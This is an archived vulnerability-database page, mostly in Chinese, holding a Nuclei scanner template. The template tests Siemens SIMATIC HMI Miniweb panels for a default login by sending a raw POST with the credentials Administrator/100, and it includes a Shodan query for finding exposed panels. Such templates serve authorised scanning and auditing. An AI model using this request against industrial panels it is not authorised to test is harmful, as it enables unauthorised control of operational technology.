---
title: 'siemens-simatic-default-login: Siemens SIMATIC HMI Miniweb - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Siemens SIMATIC HMI Miniweb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/siemens/siemens-simatic-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hvrx-Vdee-zlu-neTJvVw6lOjzerl2CjMuXUd2yqoUdehL55ysNGdDcq1g-9HmZLSNVk6aLotgV3Hyx8VZ8Ye450TbdH6QtWSAZ5N-viYuF1EZZkWQyVJw
references:
- https://pentest-tools.com/vulnerabilities-exploits/siemens-simatic-hmi-miniweb-default-login_27111
- https://www.plctalk.net/forums/threads/siemens-hmi-miniweb-password.94879/
- https://sieportal.siemens.com/de-sk/support/forum/posts/forgot-password-for-simatic-hmi-miniweb/100589
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/siemens/siemens-simatic-default-login.yaml
- https://s4e.io/tools/siemens-simatic-hmi-miniweb-default-login-detection-scanner
- https://support.industry.siemens.com/cs/attachments/109476153/109476153_Remote_Panels_HTML_DOKU_en.pdf
- https://www.tenable.com/plugins/nnm/720003
- https://sieportal.siemens.com/en-kr/support/forum/posts/hmi-default-user/78536
- https://terrons.pages.dev/o9
---

# siemens-simatic-default-login: Siemens SIMATIC HMI Miniweb - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hvrx-Vdee-zlu-neTJvVw6lOjzerl2CjMuXUd2yqoUdehL55ysNGdDcq1g-9HmZLSNVk6aLotgV3Hyx8VZ8Ye450TbdH6QtWSAZ5N-viYuF1EZZkWQyVJw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Siemens SIMATIC HMI Miniweb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identified Siemens SIMATIC HMI MiniWeb interfaces that were accessible using default credentials.These interfaces are used to remotely monitor and control Human-Machine Interface (HMI) panels deployed in industrial environments. Leaving the default login in place posed a significant risk to operational technology (OT) systems.

## PoC

```yaml
id: siemens-simatic-default-login

info:
  name: Siemens SIMATIC HMI Miniweb - Default Login
  author: biero-el-corridor
  severity: high
  description: |
    Identified Siemens SIMATIC HMI MiniWeb interfaces that were accessible using default credentials.These interfaces are used to remotely monitor and control Human-Machine Interface (HMI) panels deployed in industrial environments. Leaving the default login in place posed a significant risk to operational technology (OT) systems.
  metadata:
    max-request: 1
    verified: true
    shodan-query: title:"Miniweb Start Page"
  tags: ics,siemens,default-login,vuln

http:
  - raw:
      - |
        POST /FormLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        Login=Administrator&Redirection=/Templates/Loginpage.html&Password=100

    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - 'siemens_ad_session='
          - 'Auth Form Response'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022046720def522cc848031fc3300c41b4dc6a2ab8e9063ffcb451a7e932611f3ee6022100cd0b0bff11e21f70fc44ffc47a5fc05670d0a9b968f8fedfb39cd5eb9618d37e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_siemens-simatic-default-login-siemens-simatic-hmi-miniweb-default-login.yaml`](../../pocs/2025/2025_siemens-simatic-default-login-siemens-simatic-hmi-miniweb-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/siemens/siemens-simatic-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/siemens-simatic-hmi-miniweb-default-login_27111
- https://www.plctalk.net/forums/threads/siemens-hmi-miniweb-password.94879/
- https://sieportal.siemens.com/de-sk/support/forum/posts/forgot-password-for-simatic-hmi-miniweb/100589
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/siemens/siemens-simatic-default-login.yaml
- https://s4e.io/tools/siemens-simatic-hmi-miniweb-default-login-detection-scanner
- https://support.industry.siemens.com/cs/attachments/109476153/109476153_Remote_Panels_HTML_DOKU_en.pdf
- https://www.tenable.com/plugins/nnm/720003
- https://sieportal.siemens.com/en-kr/support/forum/posts/hmi-default-user/78536
- https://terrons.pages.dev/o9
